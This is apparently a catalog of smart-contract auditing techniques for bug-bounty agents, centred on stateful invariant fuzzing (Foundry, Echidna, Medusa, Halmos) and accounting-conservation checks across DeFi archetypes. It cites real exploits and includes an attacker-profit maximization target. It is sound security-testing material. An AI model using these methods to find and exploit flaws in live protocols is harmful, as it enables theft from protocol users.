# CATALOG V2: technique children (trimmed from the full technique catalog)

What was removed: test code (tests are written per target into the run folder), Payability lines (bounty payout framing; internal severity = damage, card C12; bounty severity lives in BOUNTY-METHODOLOGY/), source lists, child-count tables and agent build history. Nothing else was edited.
Routing is NOT in this file: `reference/catalog-routing.tsv` (class -> parents) minus `reference/catalog-na.tsv` (reasoned not-applicable children) is computed by the gate into each run's `routing.tsv`. Every routed child needs a backstop row (card C06).
Language-free GENERATORS (E1.0, E2.0, E3.1, E3.10, E7, E10, E11, E13 frames, E15.0) apply to every language; where a child names an EVM API, run its kernel on the equivalent Go / TinyGo / Hive construct.

# PART I — E1: Invariant Definition + Stateful-Fuzz Engine

## Context & Architecture Overview

Stateful invariant fuzzing is the ENGINE that all accounting-class bugs (E4), reward-drift bugs, and partial-update bugs (E3) run on. Done right, it catches bugs that reviewers AND static tools miss — because it exercises sequences of valid calls, not just single-function inputs. The three-tool stack:

- **Foundry invariant tests** — fastest iteration, tight Solidity integration, `invariant_*` prefix, handler contracts, ghost variables, `bound()` for input bounding. Configure via `[invariant]` in `foundry.toml`. Default: 256 runs × 15 depth. Source: https://getfoundry.sh/forge/invariant-testing
- **Echidna / Medusa** — Medusa won Challenge #5 (Token Sale accounting) in Solidity fuzzing comparison where Foundry failed; better for complex economic sequences. Source: https://github.com/devdacian/solidity-fuzzing-comparison
- **Halmos** — symbolic execution over ALL inputs; complements fuzzing by proving absence rather than finding presence. Found a MiniVat broken invariant in 12 seconds; stateful via symbolic selector arrays. Source: https://a16zcrypto.com/posts/article/implementing-stateful-invariant-testing-with-halmos/

Competition signal: ~1/3 of high-value engagements now ship Certora or Halmos suites; 2/3 use Foundry invariant fuzzing as cheaper baseline. (Source: https://pharosproduction.com/insights/engineering/state-of-smart-contract-audits-2026/) Invariant suites on bug bounty targets are usually ABSENT — the protocol team writes unit tests only. That's the gap.

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for THIS target (E1.0): classify every economically-meaningful quantity as conserved, monotonic, or bounded for THIS protocol's economic model; encode each as a ghost var + invariant; build the handler for whatever archetype you face. The children E1.1–E1.14 are exemplar depth-aids proven on real exploits — NEVER the complete archetype universe. If your target is a perp, CDP, LST, CLMM, option vault, prediction market, RWA, or any other shape not named below, DERIVE its laws and build the harness. A clean child list ≠ a clean method. **These archetypes are in the `## ROUTING` table at the top of this catalog (alongside oracle/lending/bridge/proxy/vault):** `perp DEX? → E1.11 + E4 + E7`; `CDP/stablecoin? → E1.12 + E4 + E8`; `CLMM (Uniswap v3/v4 fork)? → E1.13 + E4`; `LST/LRT? → E1.14 + E4 + E14`. An agent handed any of these targets must use the matching routing cell; if no entry is found, default to E1.0 and derive from scratch.

---

### E1.0 — Universal Conservation-Law Derivation (Generator — Run FIRST for Any Protocol)

- **Finds:** The complete set of invariants for whatever protocol archetype you face, including archetypes with no named harness below. Prevents skipping the method because "no harness matches my target."
- **Where / trigger:** Run E1.0 on EVERY protocol before building a harness. The named harnesses (E1.1–E1.14) are worked examples of this method — they do not define the universe.
- **Edge angle:** The #1 fuzzing failure mode is building a harness over the wrong invariant set — auditors pattern-match to a known archetype and miss the protocol's *actual* economic laws. Deriving from first principles prevents this; it surfaces invariants the protocol team didn't document.
- **The method — conserved / monotonic / bounded trichotomy:**
  1. **CONSERVED quantities** (must sum to a constant or maintain a fixed relationship across all operations): e.g., `Σ deposits − Σ withdrawals == totalAssets`, `locked_on_source == minted_on_dest`, `Σ outcome_tokens == collateral`, `long_OI_funded == short_OI_funded`. Encode as `ghost_netX` and assert `ghost_netX == protocol.readNetX()` after every handler call.
  2. **MONOTONIC quantities** (only grows or only shrinks absent a named event): e.g., `interestIndex` only increases, `totalSupply` changes only via named mint/burn, `k` in AMM only grows with fees. Encode as ghost snapshot and assert delta direction after every handler.
  3. **BOUNDED quantities** (must stay within caps/ratios at all times): e.g., `healthFactor ≥ 1e18`, `openInterest ≤ OICap`, `debtCeiling` not exceeded, `collateralRatio ≥ minRatio`. Assert as hard bounds after every handler call.
- **Derivation recipe:**
  1. Read the protocol's economic spec (whitepaper, NatSpec, docs site, test suite). Write every economic rule as a checkable statement.
  2. For each rule, decide: is the conserved/monotonic/bounded quantity a single-contract local variable, or does it span a contract boundary? Multi-contract quantities need the E1.6 ghost-var architecture.
  3. List all state-mutating functions. For each, write the expected delta for every quantity in your list.
  4. Build the handler covering all ops; set `fail_on_revert = false` first, run coverage check (E1.8), then tighten.
  5. For archetypes not named below (options, prediction markets, RWA, leveraged-yield, vote-escrow, recursive strategies): name the quantities, slot them into the trichotomy, and build the harness using E1.1–E1.5 as structural templates. Do not skip for lack of a named archetype.
- **Non-EVM note:** In Clarity (`remote_data` + Rendezvous), encode invariants as `(asserts! ...)` properties; in Move, use `aptos-stdlib::unit-test` property tests. The conserved/monotonic/bounded trichotomy applies identically across VMs.
- **RUN-IT:** The output of E1.0 is a typed list: `[(quantity_name, type: C|M|B, ghost_var, invariant_expression)]`. Hand this list to the harness builder. Example for a prediction-market (Polymarket/CTF): C: `Σ YES_tokens + Σ NO_tokens == collateral_deposited`; M: `totalOpenInterest` only increases on new position; B: `max_exposure_per_outcome ≤ cap`. Encode → build → run 1000×50. No public exploit needed — the derivation itself is the method.

---

### E1.1 — AMM Conservation Harness (x·y=k + fee accounting)

- **Finds:** Accumulated rounding errors, fee drain, LP share dilution that breaks the constant-product (or stableswap) invariant across thousands of swaps; sandwich-reachable reserve imbalance; fee accounting divergence between "fees owed" and "fees claimable."
- **Where / trigger:** Any AMM with `swap()`, `addLiquidity()`, `removeLiquidity()`, `collectFees()`. Check for custom curve math (non-Uniswap v2) — more likely to have bugs. Red flags: custom `_k()` override, fee-on-token-in vs fee-on-token-out asymmetry, multi-hop routing.
- **Edge angle:** Reviewers check single-swap math; they skip cumulative rounding over N swaps. The bug is almost never visible in one call — it emerges at depth 50+. Also: fee accumulation between reserve-update and fee-credit is a write ordering bug (E3 overlap) that fuzzing surfaces as a reservation invariant violation.
- **Detection steps:**
  1. Read the curve formula — is it x·y=k, stableswap, or custom? Note the precision (1e18 vs 1e27 vs Q64.96).
  2. Identify all state vars that contribute to reserves: `reserve0`, `reserve1`, fee accumulators, protocol fee balances.
  3. Write ghost vars: `ghost_swapVolumeIn`, `ghost_swapVolumeOut`, `ghost_feesCollected`.
  4. Write handler with `bound()` for amounts (1 to 1e22) and actor rotation (3–5 actors).
  5. Invariants to assert after every handler call: (a) `reserve0 * reserve1 >= kLast` (k can only grow with fees), (b) `token0.balanceOf(pool) >= reserve0 + protocolFees0`, (c) cumulative LP share math: `ghost_totalSharesMinted - ghost_totalSharesBurned == pool.totalSupply()`.
  6. Set `fail_on_revert = false` first to get coverage; once handlers are tight, set to `true` to catch silent failures.
- **RUN-IT (PoC):**
  Assert: `invariant_kNeverDecreases` breaks → fee-accounting bug. `invariant_supplyMatchesGhostShares` breaks → mint/burn mismatch.

---

### E1.2 — Lending Protocol Solvency + Health Factor Harness

- **Finds:** Borrow-collateral accounting bugs that allow undercollateralized borrows; bad-debt that is never socialized; liquidation math that allows over-seizing or under-seizing collateral; health factor that can be gamed to skip collateral checks.
- **Where / trigger:** Protocols with `deposit()`, `borrow()`, `repay()`, `liquidate()`, `seize()`. Extra risk if: collateral is a rebasing token, collateral valuation uses a manipulable oracle, or liquidation has a bonus parameter.
- **Edge angle:** Reviewers check liquidation formulas in isolation. The under-hunted pattern: multi-step sequences (deposit → borrow max → price drop → partial repay → re-borrow using same collateral) that expose accounting desync. Stateful fuzzing over actor pairs (borrower + liquidator) is the only way to find these.
- **Detection steps:**
  1. Map the health factor formula exactly — what does numerator and denominator consist of?
  2. Identify every state var touched in the critical path: `totalDeposited`, `totalBorrowed`, `userDebt`, `userCollateral`, interest index.
  3. Define ghost vars: `ghost_totalDeposited`, `ghost_totalBorrowed`, `ghost_totalRepaid`, `ghost_interestAccrued`.
  4. Invariants: (a) `sum(userDebt) <= totalBorrowed + tolerance` (debt accounting), (b) `for all users: healthFactor(u) >= 1e18 OR liquidatable(u) == true` (solvency), (c) `totalLiquidity >= totalDeposited - totalBorrowed` (reserve adequacy).
  5. Handler: rotate 3 borrower actors, 1 liquidator actor; call `accrue()` randomly between ops to advance interest.
  6. DeltaPrime ($69M, 2024) pattern: check that `_repayAmount` is actually bounded by user's debt — assert `repaid <= debtBefore`.
- **RUN-IT (PoC):**
  Fork a mainnet block, pin oracle prices, run. Breaking `invariant_noUndercollateralizedBorrows` = Critical finding.

---

### E1.3 — Vault / ERC-4626 Share-Asset Conservation Harness

- **Finds:** Share inflation attack, first-depositor donation attack, `totalAssets()` drift from actual balance, round-trip loss (deposit → immediate withdraw loses dust or more), share/asset ratio that can be manipulated to steal from future depositors.
- **Where / trigger:** Any `ERC4626` vault, yield aggregator, or protocol with `deposit()/mint()/withdraw()/redeem()`. Extra risk if `totalAssets()` includes external protocol value (e.g., Aave aTokens).
- **Edge angle:** The inflation attack is now widely known (crowded). The EDGE variants: (a) `previewWithdraw` vs `withdraw` discrepancy across time (interest accrual updates `totalAssets` between preview and execution), (b) round-trip invariant breaks when fee-on-entry and fee-on-exit are both nonzero, (c) strategy loss scenarios where `totalAssets()` drops but `totalSupply()` doesn't — share-to-asset ratio breaks silently.
- **Detection steps:**
  1. Read `totalAssets()` implementation — does it call external protocol? If yes, mock or use fork.
  2. Ghost vars: `ghost_netDeposits` (deposits - withdrawals in underlying), `ghost_shares_minted`, `ghost_shares_burned`.
  3. Key invariants: (a) `vault.convertToAssets(vault.totalSupply()) <= vault.totalAssets()` (no overclaiming), (b) `previewDeposit(a) == deposit(a) (in same block)` (no preview/execute discrepancy in single-block), (c) round-trip: `assets_out >= assets_in * (1 - maxLoss)` for any immediate deposit-withdraw.
  4. Test `totalAssets()` with impossible donation: `vm.deal(vault, 1e30)` — does share price suddenly jump, allowing first-depositor to drain?
- **RUN-IT (PoC):**
  Fork with `--fork-block-number` at a pinned block. Assertion fail = payable finding. OpenZeppelin published ERC-4626 manipulation risks for reference: https://www.openzeppelin.com/news/erc-4626-tokens-in-defi-exchange-rate-manipulation-risks

---

### E1.4 — Staking / Reward Distribution Harness (Ghost Index Pattern)

- **Finds:** Reward index accounting bugs — user claims more than earned, or earns zero despite staking, or global index drifts from per-user integration; flash-stake exploit (stake → claim → unstake in same block/tx captures disproportionate rewards); gauge kill doesn't update active gauge count (Velocimeter 2024).
- **Where / trigger:** Any `stake()`, `unstake()`, `claimRewards()` functions; especially MasterChef-style `rewardDebt` patterns, per-second emission models. Red flag: `rewardsPerToken` updated lazily (only on interaction).
- **Edge angle:** The rewardDebt update order bug (Tokemak 2023: bad update of `rewardDebt` in `LMPVault.sol`) is the most common HIGH finding in staking contracts. Under-hunted: the CUMULATIVE drift when `totalSupply` changes between reward distributions — the ghost index captures this where reviewers don't.
- **Detection steps:**
  1. Read `rewardsPerToken` update logic — is it called before or after balance update? Wrong order = bug.
  2. Ghost vars: `ghost_totalEmitted` (track every emission event × duration), `ghost_totalClaimed` (sum all claims).
  3. Critical invariant: `ghost_totalClaimed <= ghost_totalEmitted` (users can't claim more than emitted).
  4. Per-user invariant: `earned(user) == balance(user) × (global_index - user_last_index) / 1e18`.
  5. Flash-stake test: same-block stake → claim → unstake. Should earn zero or close to zero rewards for zero-duration stake.
  6. Velocimeter pattern: `activeGaugeCount` stays high after gauge is killed → over-emission. Assert: `sum(gauge.rewardRate) <= totalEmissionRate`.
- **RUN-IT (PoC):**
  Real finding reference: Tokemak `rewardDebt` bug (Sherlock 2023): https://github.com/sherlock-audit/2023-06-tokemak-judging/issues/819; Velocimeter active gauge count: https://github.com/sherlock-audit/2024-06-velocimeter-judging/issues/384

---

### E1.5 — Bridge / Cross-Chain Conservation Harness (Locked = Minted)

- **Finds:** Minted-on-destination exceeds locked-on-source; replay of bridge messages; nonce/sequence ID reuse; failed cancels leave accounting inconsistent.
- **Where / trigger:** Bridge contracts with `lock()`, `unlock()`, `mint()`, `burn()`, `sendMessage()`, message processing. Any protocol using LayerZero, Wormhole, Hyperlane, or custom bridge.
- **Edge angle:** Bridge auditors focus on signature validation; they skip the accounting invariant that `totalLocked(chainA) == totalMinted(chainB)`. Fuzzing the handler sequence (lock, message delivery, mint, partial failure, cancel) is where the gap is.
- **Detection steps:**
  1. Ghost vars: `ghost_totalLocked`, `ghost_totalUnlocked`, `ghost_totalMinted`, `ghost_totalBurned`.
  2. Core invariant: `ghost_totalLocked - ghost_totalUnlocked == ghost_totalMinted - ghost_totalBurned` (conservation across chains, both sides tracked in same test via mocked cross-chain call).
  3. Test failed delivery: `deliverMessage()` reverts → does locked amount remain stuck? Assert the protocol has a cancellation path and it properly decrements `ghost_totalLocked`.
  4. Replay: deliver same message ID twice — assert second delivery is rejected.
- **RUN-IT (PoC):**

---

### E1.6 — Ghost Variable Architecture for Multi-Contract Systems

- **Finds:** State drift between two or more contracts that must stay synchronized — specifically the case where reads and writes use DIFFERENT storage paths to the "same" value, so a reviewer auditing each contract alone sees no bug but the cross-contract invariant breaks.
- **Where / trigger:** Any protocol where value is recorded in Contract A (e.g., `cauldron.inputAmount`) AND re-read from Contract B (e.g., `router.orderValueInCollateral()`). Also: periphery contracts with redundant accounting, oracle aggregators that cache external values, lending protocols that route collateral through external DeFi.
- **Edge angle:** Most hunters write single-contract fuzz tests and miss this class entirely. The edge is the cross-contract reconciliation discipline: enumerate every `(storageA, shadowB)` pair that must co-vary, build a handler that exercises ALL paths that could update either side, and assert `ghost == A == B` after every call — NOT just `A == B`. The third term (the ghost) is what catches the case where both A and B are wrong in the same direction.
- **Detection steps:**
  1. **Enumerate all co-varying pairs.** For every storage variable that represents "value in the system," find every OTHER storage location that is supposed to track the same value. Common patterns: `token.balanceOf(pool)` ↔ `pool.totalAssets()` ↔ `pool.reserve`; `cauldron.inputAmount` ↔ `router.orderValue(user)`; `bridge.locked[id]` ↔ `dest.minted[id]`.
  2. **Write one ghost var per pair.** The ghost is the independently-computed "correct" value: `ghost_netDeposited` tracks `Σ deposits − Σ withdrawals` by intercepting every handler call that moves tokens. The ghost never reads from either contract — it's computed from handler inputs.
  3. **After every handler call, assert all three:** `ghost_value == contractA.getValue() == contractB.getValue()`. A violation where `ghost == contractA != contractB` means B has stale state. A violation where `ghost != contractA == contractB` means A and B were updated consistently but incorrectly. Both are bugs.
  4. **Specifically test read-vs-write path divergence:** if the protocol has two functions that update the "same" conceptual state (e.g., `sendValueInCollateral()` removes tokens, `orderValueInCollateral()` reads order state), call them in sequence and assert the post-state is self-consistent. The Abracadabra $12.9M bug was precisely this: extraction function updated token balances but not the order struct that the borrow calculation read.
  5. **For oracles / aggregators:** assert `ghost_lastPrice == oracle.latestAnswer() == aggregator.price()` and test the stale-update path (advance time past heartbeat; assert price is marked stale, not silently held).
- **RUN-IT (PoC):**
  Source: Abracadabra $12.9M (2025): https://threesigma.xyz/blog/exploit/abracadabra-gmx-defi-exploit-explained

---

### E1.7 — Halmos Symbolic Stateful Testing (Impossible-Input Completeness)

- **Finds:** Invariant violations that require EXACT input values — bugs that fuzzing misses because the trigger is a specific integer (not a range). Proves ABSENCE of bugs for bounded loop depth (stronger than fuzzing).
- **Where / trigger:** Any protocol where a reviewer suspects an off-by-one, precise rounding trigger, or exact value exploit. Particularly useful after fuzzing produces no counterexample but review intuition says a bug should exist.
- **Edge angle:** Fuzzing can find presence of bugs; Halmos proves absence up to symbolic depth. The MiniVat example: Halmos found a concrete counterexample in 12 seconds that fuzzers ran for hours on. Under-hunted: combining Halmos for stateless small-depth analysis + Foundry for stateful large-depth analysis.
- **Detection steps:**
  1. Write a `check_` function (Halmos prefix) that accepts symbolic inputs via `svm.createUint256()`.
  2. Run stateless: `halmos --function check_invariantName`.
  3. For stateful: use the selector-array pattern — `bytes4[] memory selectors = svm.createBytes4Array(depth)` → loop executing symbolically.
  4. Bind inputs to valid ranges with `vm.assume()` or `bound()` inside the symbolic loop.
  5. On counterexample: extract concrete values → write a Foundry unit test to reproduce.
- **RUN-IT (PoC):**
  Source: https://a16zcrypto.com/posts/article/implementing-stateful-invariant-testing-with-halmos/  
  Trail of Bits: https://blog.trailofbits.com/2025/02/12/the-call-for-invariant-driven-development/

---

### E1.8 — Call Summary / Coverage Verification (Ensure Fuzzer Is Actually Hitting the Bug Surface)

- **Finds:** NOT bugs directly — finds GAPS in your fuzzer's coverage that leave whole attack surfaces unexercised. A fuzzer that only exercises safe paths will never break invariants on the dangerous path.
- **Where / trigger:** Any invariant test run where `invariant_*` functions never fail. High suspicion that the fuzzer is reverting before reaching interesting state.
- **Edge angle:** Most hunters write `invariant_` tests, run them, see no failures, and conclude "no bug." The actual diagnosis: the fuzzer hit 99% reverts (out-of-bounds, wrong-actor, insufficient-balance) and never reached the interesting state. Call summaries expose this.
- **Detection steps:**
  1. Add a `ghost_callCount_functionName` counter to every handler function.
  2. Add an `invariant_callSummary()` that logs (via `console.log`) how many times each handler was actually called. This is NOT a real invariant — it's a coverage probe.
  3. Run and inspect output: if `ghost_callCount_deposit == 0`, the handler is misconfigured (wrong selector, always reverts).
  4. If a handler function always reverts, check: token approvals, balance prerequisites, ordering constraints. Fix with actor setup in `setUp()`.
  5. Use `targetSelector()` to whitelist only functions relevant to the bug you're hunting — cuts noise and increases depth on the attack path.
- **RUN-IT:**
  Source: https://getfoundry.sh/forge/invariant-testing (targetSelector), https://threesigma.xyz/blog/foundry/foundry-cheatcodes-invariant-testing (call summaries)

---

### E1.9 — Medusa vs Foundry: When to Use Which (and How to Win with Medusa)

- **Finds:** Accounting and economic sequence bugs that Foundry's random-selector approach misses because they require specific ordering: A→B→A patterns, time-gated state machines.
- **Where / trigger:** Any protocol where the bug manifests only after a specific sequence of 4+ operations that share no obvious randomness (e.g., stake → advance time → change rate → claim). Medusa won Challenge #5 (Token Sale) where all other fuzzers failed.
- **Edge angle:** Everyone on bug bounties uses Foundry. Medusa uses coverage-guided fuzzing (like AFL) — it tracks which code branches have been covered and mutates inputs to explore NEW branches. This means it naturally discovers the exact sequence needed to trigger a multi-step accounting bug.
- **Detection steps:**
  1. Clone https://github.com/devdacian/solidity-fuzzing-comparison — run the same target with both Foundry and Medusa.
  2. If Foundry fails to break an invariant after 10,000 runs × depth 50, switch to Medusa.
  3. Configure `medusa.json`: `"corpusDirectory": "corpus/"` to save seed corpus; `"testLimit": 1000000`.
  4. Write same handler + invariant in Medusa format (same Solidity, different runner) — or use Recon's scaffold: https://getrecon.xyz/blog
  5. For the Token Sale class of bug: Medusa's corpus-guided approach finds the exact `purchaseAmount` that triggers accounting divergence within minutes.
- **RUN-IT:**
  Source: https://github.com/devdacian/solidity-fuzzing-comparison

---

### E1.10 — Echidna Property Classes for DeFi (Beyond Simple Assertions)

- **Finds:** Protocol-level behavioral properties that span multiple contract interactions — especially "dipping-below-floor" properties and monotonicity violations that Foundry's stateful fuzzer underweights.
- **Where / trigger:** Any protocol with monotonic invariants (TVL only goes up on deposits, interest index only increases, share price never decreases absent strategy loss).
- **Edge angle:** Echidna supports `property` mode (assert false = violation), `assertion` mode (revert = violation), and `optimization` mode (maximize/minimize a value — excellent for finding "maximum damage" from an exploit). The optimization mode is unused by most hunters.
- **Detection steps:**
  1. Write standard Echidna properties in `property` mode.
  2. Then write an `optimization` target: `function echidna_maximize_profit() external returns (int256) { return int256(attacker.balance - initial_attacker_balance); }` — Echidna will find the exact sequence that MAXIMIZES attacker profit.
  3. The optimization output IS the PoC sequence — extract concrete call sequence from Echidna's output.
  4. Translate to Foundry fork test for final proof: `forge test --fork-url $RPC --match-test testEchidnaFoundSomething`.
- **RUN-IT:**
  Trail of Bits recommendation: https://blog.trailofbits.com/2025/02/12/the-call-for-invariant-driven-development/

---

### E1.11 — Perp-DEX Solvency + Funding Conservation Harness

- **Finds:** Vault insolvency (Σ trader PnL claims exceed vault assets); funding-conservation breaks (longs-pay ≠ shorts-receive in a funding period); OI-cap enforcement failures; ADL/socialized-loss accounting errors; insurance fund drain.
- **Where / trigger:** GMX-style vault-as-counterparty DEXes, dYdX-style orderbook perps, Hyperliquid-class perpetuals. Functions: `openPosition()`, `closePosition()`, `addMargin()`, `removeMargin()`, `settleFunding()`, `liquidate()`, `ADL()`. Highest-value omission from the five canonical archetypes.
- **Edge angle:** Funding accrual is SIGNED (negative funding flips payer/receiver) and PATH-DEPENDENT across mark-price updates — reviewers check the formula in isolation; fuzzing across funding epochs with mark-price jumps is the only way to surface drift. ADL/socialized-loss is specifically undertested: deleveraging a winner must credit the EXACT shortfall, no value creation.
- **Detection steps:**
  1. Classify quantities (E1.0 trichotomy):
     - **Conserved:** `Σ all trader collateral + insuranceFund == vaultAssets`; funding payments: `ghost_netFundingPaid == ghost_netFundingReceived` each epoch.
     - **Bounded:** `openInterestLong ≤ OICap`; `openInterestShort ≤ OICap`; `skew ≤ maxSkew`; `Σ unrealized trader PnL claims ≤ vaultAssets` (the vault-solvency invariant).
     - **Monotonic (conditional):** `insuranceFund` only decreases on liquidation shortfall; `cumulativeFundingRate` is monotonic between mark-price resets.
  2. Ghost vars: `ghost_netFundingPaid`, `ghost_netFundingReceived`, `ghost_totalCollateral`, `ghost_vaultAssets`.
  3. Handler ops: `{openLong, openShort, closePartial, addMargin, removeMargin, settleFunding, liquidate, ADL}`. Between ops, advance mark price via mocked oracle (use `vm.mockCall` on the oracle feed).
  4. Invariants: `invariant_vaultSolvent` (`vaultAssets ≥ Σ positionEquity at current mark`), `invariant_fundingConserved`, `invariant_OICapHeld`, `invariant_insuranceNeverNegative`.
  5. Specific ADL test: force a position to loss > collateral, trigger ADL. Assert: winning counterparty credited exactly the shortfall, not more.
- **RUN-IT (PoC):**
  Fork the target mainnet block. `invariant_vaultSolvent` break = CRITICAL. No specific single exploit cited (pattern class); GMX vault-solvency and Hyperliquid liquidation incidents are comparable in scale.

---

### E1.12 — Stablecoin / CDP Peg + Debt-Ceiling + Auction Harness

- **Finds:** Peg band violations (totalDebt × price > totalCollateral × ratio); debt-ceiling bypass; surplus-buffer or bad-debt-auction accounting errors; redemption ordering by collateral ratio violated; stability-pool offset accounting breaks.
- **Where / trigger:** Maker/MCD-style CDPs, Liquity-style troves, crvUSD / GHO lending, any protocol with `openTrove()`, `borrow()`, `redeem()`, `liquidate()`, `auction()`.
- **Edge angle:** Stability-pool offset accounting is the highest-value under-hunted invariant: when a trove is liquidated via the stability pool, `Σ SP_LUSD_absorbed == trove_debt_cancelled` and `Σ collateral_distributed == trove_collateral_seized`. A rounding error here permanently leaks either LUSD or ETH from the stability pool. Redemption ordering (must redeem lowest-ICR trove first) is a second distinct invariant reviewers check only spot-fashion.
- **Detection steps:**
  1. Conserved: `totalDebt == Σ trove.debt`; `totalCollateral == Σ trove.collateral`; after SP liquidation: `ghost_SP_LUSD_before − absorbed == ghost_SP_LUSD_after`.
  2. Bounded: `ICR(trove) ≥ MCR` for all non-liquidatable troves; `totalDebt ≤ debtCeiling`.
  3. Handler: `{openTrove, closeTrove, adjustTrove, redeem, liquidateSP, liquidateAuction, provideToSP, withdrawFromSP}`. Vary oracle price to trigger liquidation states.
  4. Invariant: `invariant_globalDebtCeiling`, `invariant_allTrovesAboveMCR`, `invariant_spOffsetConserved`.
  5. Redemption order test: assert that `redeem(amount)` always hits the lowest-ICR trove first (sort all troves by ICR; verify the one redeemed matches the minimum).
- **RUN-IT (PoC):**
  No public exploit — structural/latent. Comparable pattern: Liquity trove ordering assumptions (widely analyzed but no public single exploit at scale); crvUSD soft-liquidation accounting.

---

### E1.13 — Concentrated-Liquidity (Uniswap v3 / v4 Hook) Tick + Fee-Growth Harness

- **Finds:** `feeGrowthInside` drift between ticks (fee credited to wrong range); `liquidityNet` at tick boundaries not summing to zero; hook invariant violations in v4 (hook mutates pool state in a way that breaks the core accounting); cross-tick position accounting errors.
- **Where / trigger:** Uniswap v3 forks, custom CLMM (Ambient, Maverick), and especially Uniswap v4 hooks that implement custom accounting. E1.1's x·y=k harness does NOT cover this — tick accounting is a separate invariant family.
- **Edge angle:** Reviewers check single-tick math; they skip `feeGrowthInside0/1X128` accumulation across multiple tick crossings and position lifetimes. v4 hooks introduce new mutation surfaces (beforeSwap/afterSwap hooks that can modify sqrtPriceX96) that break existing v3 invariants — almost nobody fuzz-tests hook ↔ core interactions.
- **Detection steps:**
  1. Conserved: `Σ liquidityNet across all ticks == 0` (Uniswap v3 invariant); `feeGrowthGlobal0X128 ≥ feeGrowthInside0X128(position)` (monotonic accumulation never reverses).
  2. Bounded: `sqrtPriceX96 ∈ [MIN_SQRT_RATIO, MAX_SQRT_RATIO]`; `liquidity ≥ 0` at current tick.
  3. Handler: `{mint(position), burn(position), swap(amountIn, zeroForOne), collect(position), crossTick}`. Cross multiple tick boundaries in a single swap.
  4. v4-specific: add `{hookBeforeSwap, hookAfterSwap}` callbacks; assert pool's `sqrtPriceX96` is unchanged by a hook that is not supposed to modify price.
  5. Fee-growth test: mint a position, perform 100 swaps (some crossing position's tick range), burn position, assert `fees_collected ≈ feeGrowthInside × liquidity / Q128`.
- **RUN-IT (PoC):**
  Uniswap v3 core invariants: https://github.com/Uniswap/v3-core/blob/main/contracts/UniswapV3Pool.sol. v4 hooks: https://docs.uniswap.org/contracts/v4/overview. No single large public exploit — structural/latent on custom forks and hook implementations.

---

### E1.14 — LST / LRT Rebase + Withdrawal-Queue + Slashing Harness

- **Finds:** Rebasing share accounting errors (stETH-style: `sharesOf(user) × sharePrice ≠ expectedBalance`); validator-exit/withdrawal-queue conservation (ETH requested for withdrawal does not materialize); slashing socialization (one validator's slash must reduce ALL holders proportionally, not just late redeemers); EigenLayer-style restaking delegation/slashing invariant breaks.
- **Where / trigger:** Lido / Rocket Pool forks, ether.fi / EigenLayer restaking protocols, any `submit()`, `requestWithdrawal()`, `claimWithdrawal()`, `slash()`, `reportBeaconBalance()` pattern.
- **Edge angle:** Slashing socialization is structurally identical to the loss-socialization bug in E4.9 but in a rebasing context: if a slash is applied BEFORE some users exit but AFTER others, the post-slash rebase must reduce shares proportionally for ALL remaining holders. An implementation that applies the slash only at claim-time lets early exiters escape unhurt while late claimers take the full loss. High-value, under-hunted because it requires advancing a multi-epoch withdrawal queue in the harness.
- **Detection steps:**
  1. Conserved: `Σ sharesOf(user) == totalShares`; `totalPooledEther == beaconBalance + buffered`; after any slash: `sharePrice_after = sharePrice_before × (1 − slashFraction)` for all holders simultaneously.
  2. Monotonic: `sharePrice` only decreases on slash, only increases on rewards (never bounces without a named event).
  3. Bounded: `withdrawalQueueEther == Σ pendingWithdrawalAmounts`; `delegatedStake(operator) ≤ maxStake`.
  4. Handler: `{stake, requestWithdrawal, finalizeWithdrawal, reportRewards, reportSlash, delegateToOperator}`. Advance oracle epoch between ops via `vm.warp`.
  5. Slashing socialization test: Alice stakes → Bob stakes → validator slashed → Alice exits → Bob exits. Assert `aliceReceived + bobReceived == totalEthAfterSlash` (no free lunch for early exiters).
- **RUN-IT (PoC):**
  No single public exploit at scale — structural/latent on LRT forks and custom LST implementations. Comparable: EigenLayer slashing design analysis (multiple audits, 2024). Source: https://docs.eigenlayer.xyz/

---

# PART II — E4: Accounting Conservation & Reward/Emission Drift

## Context

Erroneous accounting is the #1 finding class in competitive audits (~26.6% of contest findings per methodology source). The pattern: **two or more state variables that must sum to a constant drift apart** due to one path updating one variable but not the other. The fuzzing engine (E1) is the instrument; E4 is the catalog of WHAT INVARIANTS to define and WHICH BUG PATTERNS to hunt.

Real losses grounded in this class (all cited below):
- Abracadabra/GMX CauldronV4 $12.9M (2025) — ghost collateral after failed deposit
- Tokemak LMPVault $LOST — rewardDebt wrong-update order
- Olympus rewardDebt 36-decimal mismatch
- Velocimeter gauge-kill miscount → over-emission
- Penpie $LOST — reward claims exceeded earned via reentrant state manipulation
- DeltaPrime $69M — unbounded repayAmount
- Yearn yETH $9M — fixed-point solver collapse on add/remove

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for THIS target: for any set of state variables that must sum to / track a constant relationship, write the conservation invariant. The eight patterns below (E4.1–E4.8) are the highest-EV starting points, not the full accounting surface. Always additionally consider: loss-socialization / first-redeemer-advantage (E4.9), streaming/vesting conservation (E4.10), signed/negative accounting (perp funding, net-debt that can flip sign), multi-collateral per-asset drift (aggregate fine, one asset's ledger drifts), decimal-scale interaction (6-dp USDC vs 18-dp internal — the accounting-scale math, distinct from the token itself), and voting-power conservation (ERC20Votes / ve-lock supply across delegate moves). A clean child list ≠ a clean method; keep hunting variants not listed here.

---

### E4.1 — Σ-Conservation (totalAssets = Σ deposits − Σ withdrawals)

- **Finds:** The fundamental conservation law — any path that can remove assets from the pool without decreasing the protocol's internal accounting figure. Causes: fee paths that bypass `totalAssets`, external yield that inflates `totalAssets` without matching shares, strategy losses that reduce `totalAssets` without socializing to shareholders.
- **Where / trigger:** Vault contracts, lending pools, AMM reserve tracking. Any function that transfers tokens OUT that is not the primary `withdraw()` path (e.g., `sweep()`, `emergencyExit()`, `recoverToken()`).
- **Edge angle:** Conservation is obvious for `deposit()` and `withdraw()` — reviewers check those. The edge: admin-callable or edge-case paths (`sweep()`, `collectFees()`, `rescueTokens()`) that transfer tokens without touching `totalAssets`. Also: ERC-777 token hooks that trigger re-entrancy and cause double-counting.
- **Detection steps:**
  1. List EVERY function that calls `token.transfer()` or `token.safeTransfer()` OUT of the pool.
  2. For each: trace whether `totalAssets` or `totalDeposited` is decremented by the same amount.
  3. Ghost var: `ghost_netDeposited = sum(deposits) - sum(withdrawals)`.
  4. Invariant: `token.balanceOf(pool) >= ghost_netDeposited` (actual balance at least as large as accounting) and `pool.totalAssets() <= token.balanceOf(pool)` (accounting never exceeds reality).
  5. Test `sweep()` / `recoverToken()` → does it reduce `totalAssets`? If no, it's a conservation violation.
- **RUN-IT (PoC):**
